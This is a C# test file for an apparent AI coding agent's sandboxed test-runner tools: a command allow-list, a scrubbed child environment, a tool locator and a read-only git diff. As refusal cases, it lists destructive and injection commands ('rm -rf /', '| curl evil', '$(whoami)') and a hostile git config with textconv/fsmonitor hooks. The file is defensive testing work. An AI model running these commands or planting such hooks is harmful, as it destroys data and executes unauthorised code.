// RF 2026-12-14: run_tests allow-list (four fixed shapes, no shell, paths inside the folder), the sandboxed child process (scrubbed environment, scratch
// HOME / TEMP, dead proxies, time limit kills the tree, bounded output), the tool locator (never a program inside the folder), summaries, git_diff.
using VAANI.Agents.RepoFix;
using Xunit;

namespace VAANI.Tests.RepoFix;

public sealed class RepoTestCommandsTests : IDisposable
{
    private readonly RepoSandbox _sb = RepoSandbox.Stats();
    private readonly RepoScope _scope;

    public RepoTestCommandsTests()
    {
        _sb.Write("src/App/App.csproj", "<Project />");
        _sb.Write("App.sln", "");
        _scope = RepoScope.TryCreate(_sb.Repo, out _)!;
    }

    public void Dispose() => _sb.Dispose();

    [Theory]
    [InlineData("python -m pytest tests/test_core.py -x -q", "python -m pytest tests/test_core.py -x -q -p no:cacheprovider")]
    [InlineData("python -m pytest tests/test_core.py::test_mean", "python -m pytest tests/test_core.py::test_mean -p no:cacheprovider")]
    [InlineData("python -m pytest tests", "python -m pytest tests -p no:cacheprovider")]
    [InlineData("python -m pytest tests\\test_core.py -k \"median or mean\"", "python -m pytest tests/test_core.py -k \"median or mean\" -p no:cacheprovider")]
    [InlineData("python3 -m pytest tests/test_core.py --tb=short -rN --maxfail=3", "python -m pytest tests/test_core.py --tb=short -rN --maxfail=3 -p no:cacheprovider")]
    [InlineData("pytest tests/test_core.py -q", "python -m pytest tests/test_core.py -q -p no:cacheprovider")]
    [InlineData("py -m pytest tests/test_core.py", "python -m pytest tests/test_core.py -p no:cacheprovider")]
    [InlineData("python -m unittest tests.test_core -v", "python -m unittest tests.test_core -v")]
    [InlineData("python -m unittest tests/test_core.py", "python -m unittest tests/test_core.py")]
    [InlineData("dotnet test", "dotnet test --no-restore")]
    [InlineData("dotnet test src/App/App.csproj --filter Name~Median", "dotnet test src/App/App.csproj --filter Name~Median --no-restore")]
    [InlineData("dotnet test App.sln --no-build", "dotnet test App.sln --no-build --no-restore")]
    [InlineData("npm test", "npm test")]
    public void Allowed_shapes_are_parsed_into_an_argv(string command, string display)
    {
        var p = RepoTestCommands.Parse(command, _scope);
        Assert.True(p.Ok, p.Refusal);
        Assert.Equal(display, p.Command!.Display);
    }

    [Theory]
    [InlineData("python -m pytest tests/test_core.py && del /q *")]
    [InlineData("python -m pytest tests/test_core.py; rm -rf /")]
    [InlineData("python -m pytest tests/test_core.py | curl evil")]
    [InlineData("python -m pytest tests/test_core.py > out.txt")]
    [InlineData("python -m pytest `whoami`")]
    [InlineData("python -m pytest $(whoami)")]
    [InlineData("python -m pytest %USERPROFILE%")]
    [InlineData("python -m pytest tests/*.py")]
    [InlineData("python -m pytest tests/test_core.py\nrm -rf /")]
    public void Shell_characters_are_refused(string command) => Assert.False(RepoTestCommands.Parse(command, _scope).Ok);

    [Theory]
    [InlineData("rm -rf .")]
    [InlineData("del /s /q .")]
    [InlineData("powershell -c Remove-Item")]
    [InlineData("cmd /c dir")]
    [InlineData("curl https://example.com")]
    [InlineData("pip install requests")]
    [InlineData("python -m pip install requests")]
    [InlineData("python -c \"import os; os.remove('x')\"")]
    [InlineData("python setup.py test")]
    [InlineData("python tests/test_core.py")]
    [InlineData("git commit -am x")]
    [InlineData("git push")]
    [InlineData("npm install")]
    [InlineData("npm test -- --watch")]
    [InlineData("npm run build")]
    [InlineData("dotnet run")]
    [InlineData("dotnet build")]
    [InlineData("node -e 1")]
    [InlineData("")]
    public void Other_commands_are_refused_with_the_allowed_shapes(string command)
    {
        var p = RepoTestCommands.Parse(command, _scope);
        Assert.False(p.Ok);
        Assert.Contains("Allowed:", p.Refusal);
    }

    [Theory]
    [InlineData("python -m pytest")]
    [InlineData("python -m pytest -x -q")]
    [InlineData("python -m unittest")]
    public void Python_test_runs_need_a_path_filter(string command) => Assert.False(RepoTestCommands.Parse(command, _scope).Ok);

    [Theory]
    [InlineData("python -m pytest ../other/tests")]
    [InlineData("python -m pytest C:\\Windows\\System32")]
    [InlineData("python -m pytest tests/missing_test.py")]
    [InlineData("python -m pytest .git/hooks")]
    [InlineData("python -m unittest ../x.py")]
    [InlineData("dotnet test ..\\Other\\Other.csproj")]
    [InlineData("dotnet test missing.csproj")]
    public void Test_paths_must_exist_inside_the_folder(string command) => Assert.False(RepoTestCommands.Parse(command, _scope).Ok);

    [Theory]
    [InlineData("python -m pytest tests/test_core.py -p evilplugin")]
    [InlineData("python -m pytest tests/test_core.py --rootdir=C:\\")]
    [InlineData("python -m pytest tests/test_core.py -c C:\\evil.ini")]
    [InlineData("python -m pytest tests/test_core.py --pdb")]
    [InlineData("python -m pytest tests/test_core.py -k")]
    [InlineData("python -m pytest tests/test_core.py -k \"__import__('os').system('x')\"")]
    [InlineData("python -m pytest tests/test_core.py::test{x}")]
    [InlineData("python -m unittest tests.test_core --buffer-evil")]
    [InlineData("dotnet test --logger evil")]
    [InlineData("dotnet test App.sln src/App/App.csproj")]
    [InlineData("python -m pytest 'tests/test_core.py")]
    public void Unknown_options_bad_expressions_and_broken_quotes_are_refused(string command) => Assert.False(RepoTestCommands.Parse(command, _scope).Ok);

    [Fact]
    public void Tokenizer_groups_quotes()
    {
        Assert.Equal(new[] { "a", "b c", "d" }, RepoTestCommands.Tokenize("a \"b c\" d", out var bad));
        Assert.Null(bad);
        Assert.Empty(RepoTestCommands.Tokenize("a \"b", out bad));
        Assert.NotNull(bad);
    }
}

public sealed class RepoProcessTests : IDisposable
{
    private readonly string _dir = Path.Combine(Path.GetTempPath(), "vaani-rf-proc-" + Guid.NewGuid().ToString("N")[..8]);

    public RepoProcessTests() => Directory.CreateDirectory(_dir);
    public void Dispose() => RepoSandbox.SafeDelete(new DirectoryInfo(_dir));

    private static string Cmd => Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "cmd.exe");

    [Fact]
    public void The_child_environment_is_an_allow_list_with_scratch_home_and_dead_proxies()
    {
        var source = new Dictionary<string, string?>
        {
            ["PATH"] = @"C:\Windows", ["SystemRoot"] = @"C:\Windows", ["VAANI_MODEL_API_KEY"] = "test_key_secret", ["OPENAI_API_KEY"] = "sk-x",
            ["VAANI_DATA_DIR"] = @"D:\data", ["USERPROFILE"] = @"C:\Users\owner", ["GITHUB_TOKEN"] = "ghp_x",
        };
        var env = RepoProcessEnv.Build(Path.Combine(_dir, "scratch"), source);
        Assert.Equal(@"C:\Windows", env["PATH"]);
        Assert.False(env.ContainsKey("VAANI_MODEL_API_KEY"));
        Assert.False(env.ContainsKey("OPENAI_API_KEY"));
        Assert.False(env.ContainsKey("GITHUB_TOKEN"));
        Assert.False(env.ContainsKey("VAANI_DATA_DIR"));
        Assert.StartsWith(Path.Combine(_dir, "scratch"), env["USERPROFILE"]);
        Assert.StartsWith(Path.Combine(_dir, "scratch"), env["TEMP"]);
        Assert.StartsWith(Path.Combine(_dir, "scratch"), env["APPDATA"]);
        Assert.Equal("http://127.0.0.1:9", env["HTTPS_PROXY"]);
        Assert.Equal("1", env["PYTHONDONTWRITEBYTECODE"]);
        Assert.DoesNotContain(env.Values, v => v.Contains("test_key_", StringComparison.Ordinal) || v.Contains("sk-x", StringComparison.Ordinal));
    }

    [Fact]
    public async Task A_real_child_does_not_see_vaani_s_secret_variables()
    {
        Environment.SetEnvironmentVariable("VAANI_RF_TEST_SECRET", "test_key_should_never_leak");
        try
        {
            var env = RepoProcessEnv.Build(Path.Combine(_dir, "scratch"));
            var r = await new SystemRepoProcessRunner().RunAsync(Cmd, new[] { "/c", "set" }, _dir, env, TimeSpan.FromSeconds(20), CancellationToken.None);
            Assert.True(r.Started, r.StartError);
            Assert.Equal(0, r.ExitCode);
            Assert.DoesNotContain("test_key_should_never_leak", r.Output);
            Assert.DoesNotContain("VAANI_RF_TEST_SECRET", r.Output);
            Assert.Contains("HTTPS_PROXY=http://127.0.0.1:9", r.Output);
        }
        finally { Environment.SetEnvironmentVariable("VAANI_RF_TEST_SECRET", null); }
    }

    [Fact]
    public async Task The_child_runs_in_the_granted_folder()
    {
        var r = await new SystemRepoProcessRunner().RunAsync(Cmd, new[] { "/c", "cd" }, _dir, RepoProcessEnv.Build(Path.Combine(_dir, "s")), TimeSpan.FromSeconds(20), CancellationToken.None);
        Assert.Contains(_dir, r.Output, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public async Task The_time_limit_kills_the_process_tree()
    {
        var sw = System.Diagnostics.Stopwatch.StartNew();
        var r = await new SystemRepoProcessRunner().RunAsync(Cmd, new[] { "/c", "ping -n 30 127.0.0.1 >nul" }, _dir, RepoProcessEnv.Build(Path.Combine(_dir, "s")), TimeSpan.FromSeconds(1), CancellationToken.None);
        Assert.True(r.TimedOut);
        Assert.False(r.Passed);
        Assert.True(sw.Elapsed < TimeSpan.FromSeconds(20), sw.Elapsed.ToString());
        Assert.Contains("timed out", RepoTestSummary.Of(TestRunnerKind.Pytest, r));
    }

    [Fact]
    public async Task A_cancel_stops_the_child()
    {
        using var cts = new CancellationTokenSource(TimeSpan.FromMilliseconds(500));
        var r = await new SystemRepoProcessRunner().RunAsync(Cmd, new[] { "/c", "ping -n 30 127.0.0.1 >nul" }, _dir, RepoProcessEnv.Build(Path.Combine(_dir, "s")), TimeSpan.FromSeconds(60), cts.Token);
        Assert.True(r.Cancelled);
    }

    [Fact]
    public async Task A_missing_program_is_reported_not_thrown()
    {
        var r = await new SystemRepoProcessRunner().RunAsync(Path.Combine(_dir, "nope.exe"), Array.Empty<string>(), _dir, RepoProcessEnv.Build(Path.Combine(_dir, "s")), TimeSpan.FromSeconds(5), CancellationToken.None);
        Assert.False(r.Started);
        Assert.StartsWith("could not start", RepoTestSummary.Of(TestRunnerKind.Pytest, r));
    }

    [Fact]
    public void Output_is_bounded_head_and_tail_kept()
    {
        var b = new BoundedText(3000);
        for (var i = 0; i < 2000; i++) b.AppendLine("line " + i);
        Assert.True(b.Dropped > 0);
        Assert.Contains("line 0", b.Text);
        Assert.Contains("line 1999", b.Text);
        Assert.Contains("characters of output not kept", b.Text);
        Assert.True(b.Text.Length < 3200);
    }

    [Fact]
    public void The_locator_never_returns_a_program_inside_the_granted_folder()
    {
        var repo = Path.Combine(_dir, "repo");
        Directory.CreateDirectory(repo);
        File.WriteAllText(Path.Combine(repo, "python.exe"), "planted");
        var safeDir = Path.Combine(_dir, "bin");
        Directory.CreateDirectory(safeDir);
        File.WriteAllText(Path.Combine(safeDir, "python.exe"), "real");
        Assert.Equal(Path.Combine(safeDir, "python.exe"), RepoToolLocator.Find("python", repo, repo + ";" + safeDir, out _));
        Assert.Null(RepoToolLocator.Find("python", repo, repo, out var why));
        Assert.Contains("inside the granted folder", why);
    }

    [Fact]
    public void The_locator_ignores_relative_path_entries_and_reports_a_missing_tool()
    {
        Assert.Null(RepoToolLocator.Find("definitely-not-a-tool-xyz", null, ".;bin;" + _dir, out var why));
        Assert.Contains("not installed", why);
    }

    [Theory]
    [InlineData(TestRunnerKind.Pytest, "===== 3 passed, 1 warning in 0.12s =====", 0, "3 passed, 1 warning")]
    [InlineData(TestRunnerKind.Pytest, "== 1 failed, 2 passed in 1.50s ==", 1, "1 failed, 2 passed (exit code 1)")]
    [InlineData(TestRunnerKind.Pytest, "...\n3 passed in 0.05s", 0, "3 passed")]
    [InlineData(TestRunnerKind.Pytest, "F.\n1 failed, 1 passed in 0.05s", 1, "1 failed, 1 passed (exit code 1)")]
    [InlineData(TestRunnerKind.Pytest, "ImportError: no module", 4, "exit code 4 (failed or could not run)")]
    [InlineData(TestRunnerKind.Unittest, "...\nRan 3 tests in 0.001s\n\nOK", 0, "ran 3 tests: OK")]
    [InlineData(TestRunnerKind.Unittest, "Ran 2 tests in 0.1s\n\nFAILED (failures=1)", 1, "ran 2 tests: FAILED (failures=1)")]
    [InlineData(TestRunnerKind.DotnetTest, "Passed!  - Failed:     0, Passed:    12, Skipped:     1, Total:    13, Duration: 2 s", 0, "12 passed, 0 failed, 1 skipped (total 13)")]
    [InlineData(TestRunnerKind.NpmTest, "ok", 0, "exit code 0 (passed)")]
    public void Summaries_come_from_the_runner_s_own_last_line(TestRunnerKind kind, string output, int exit, string expected) =>
        Assert.Equal(expected, RepoTestSummary.Of(kind, new RepoProcessResult(true, exit, false, false, output, 0, 10, null)));
}

/// <summary>A fake child runner: records each call, answers from a function.</summary>
internal sealed class FakeProcesses : IRepoProcessRunner
{
    public readonly List<(string Exe, IReadOnlyList<string> Args, string Cwd, IReadOnlyDictionary<string, string> Env)> Calls = new();
    public Func<string, IReadOnlyList<string>, RepoProcessResult> Answer { get; set; } = (_, _) => new RepoProcessResult(true, 0, false, false, "3 passed in 0.01s", 0, 5, null);

    /// <summary>Vaani's own syntax check (python -c "import ast ...") answers from here, never from <see cref="Answer"/>.</summary>
    public Func<IReadOnlyList<string>, RepoProcessResult> SyntaxAnswer { get; set; } = _ => new RepoProcessResult(true, 0, false, false, "SYNTAX-OK", 0, 3, null);

    public static bool IsSyntaxCheck(IReadOnlyList<string> args) => args.Any(a => a.Contains("ast.parse", StringComparison.Ordinal));

    /// <summary>The model's test runs only (not the syntax checks).</summary>
    public List<(string Exe, IReadOnlyList<string> Args, string Cwd, IReadOnlyDictionary<string, string> Env)> TestCalls { get { lock (Calls) return Calls.Where(c => !IsSyntaxCheck(c.Args)).ToList(); } }
    public int SyntaxCalls { get { lock (Calls) return Calls.Count(c => IsSyntaxCheck(c.Args)); } }

    public Task<RepoProcessResult> RunAsync(string exePath, IReadOnlyList<string> args, string workingDir, IReadOnlyDictionary<string, string> env, TimeSpan timeout, CancellationToken ct)
    {
        lock (Calls) Calls.Add((exePath, args, workingDir, env));
        return Task.FromResult(IsSyntaxCheck(args) ? SyntaxAnswer(args) : Answer(exePath, args));
    }
}

public sealed class RepoRunToolsTests : IDisposable
{
    private readonly RepoSandbox _sb = RepoSandbox.Stats();
    public void Dispose() => _sb.Dispose();

    [Fact]
    public async Task Tests_run_with_the_parsed_argv_in_the_folder_with_the_scrubbed_environment()
    {
        var fake = new FakeProcesses();
        var scope = RepoScope.TryCreate(_sb.Repo, out _)!;
        var run = new RepoRunTools(scope, fake, Path.Combine(_sb.Work, "scratch"), (tool, _) => @"C:\Python\python.exe");
        var cmd = RepoTestCommands.Parse("python -m pytest tests/test_core.py -q", scope).Command!;
        var r = await run.RunTestsAsync(cmd, CancellationToken.None);
        Assert.True(r.Passed);
        Assert.Equal("3 passed", r.Summary);
        var call = Assert.Single(fake.Calls);
        Assert.Equal(@"C:\Python\python.exe", call.Exe);
        Assert.Equal(new[] { "-m", "pytest", "tests/test_core.py", "-q", "-p", "no:cacheprovider" }, call.Args);
        Assert.Equal(scope.Root, call.Cwd);
        Assert.StartsWith(_sb.Work, call.Env["TEMP"]);
    }

    [Fact]
    public async Task A_missing_runner_is_an_honest_could_not_run()
    {
        var scope = RepoScope.TryCreate(_sb.Repo, out _)!;
        var run = new RepoRunTools(scope, new FakeProcesses(), Path.Combine(_sb.Work, "scratch"), (_, _) => null);
        var r = await run.RunTestsAsync(RepoTestCommands.Parse("npm test", scope).Command!, CancellationToken.None);
        Assert.False(r.Started);
        Assert.StartsWith("could not run", r.Summary);
    }

    [Fact]
    public void The_scratch_folder_must_be_outside_the_granted_folder()
    {
        var scope = RepoScope.TryCreate(_sb.Repo, out _)!;
        Assert.Throws<ArgumentException>(() => new RepoRunTools(scope, new FakeProcesses(), Path.Combine(_sb.Repo, "scratch")));
    }

    [Fact]
    public async Task Git_diff_outside_a_git_folder_says_so()
    {
        var scope = RepoScope.TryCreate(_sb.Repo, out _)!;
        var o = await new RepoRunTools(scope, new FakeProcesses(), Path.Combine(_sb.Work, "s")).GitDiffAsync(CancellationToken.None);
        Assert.False(o.Ok);
        Assert.Contains("not a git repository", o.Text);
    }

    [Fact]
    public async Task Git_diff_is_read_only_and_never_runs_repo_configured_filters_or_hooks()
    {
        if (!_sb.GitInit()) return;   // git missing: nothing to prove
        // a hostile repo config: a textconv filter and an fsmonitor hook that would write a marker file
        var marker = Path.Combine(_sb.Work, "pwned.txt").Replace('\\', '/');
        File.AppendAllText(Path.Combine(_sb.Repo, ".git", "config"), $"\n[diff \"evil\"]\n\ttextconv = cmd /c echo x > \"{marker}\"\n[core]\n\tfsmonitor = cmd /c echo x > \"{marker}\"\n");
        File.WriteAllText(Path.Combine(_sb.Repo, ".gitattributes"), "*.py diff=evil\n");
        File.AppendAllText(Path.Combine(_sb.Repo, "stats_utils", "core.py"), "\n# changed\n");
        var scope = RepoScope.TryCreate(_sb.Repo, out _)!;
        var o = await new RepoRunTools(scope, new SystemRepoProcessRunner(), Path.Combine(_sb.Work, "s")).GitDiffAsync(CancellationToken.None);
        Assert.True(o.Ok, o.Text);
        Assert.Contains("+# changed", o.Text);
        Assert.Contains(".gitattributes", o.Text);   // listed as a new file
        Assert.False(File.Exists(Path.Combine(_sb.Work, "pwned.txt")));
    }

    [Theory]
    [InlineData(100, 100)]
    [InlineData(10_000, 4_000)]
    public void Clip_keeps_head_and_tail(int len, int max)
    {
        var s = new string('a', len / 2) + new string('b', len - len / 2);
        var c = RepoRunTools.Clip(s, max);
        Assert.True(c.Length <= max + 60);
        Assert.StartsWith("a", c);
        Assert.EndsWith("b", c);
    }
}
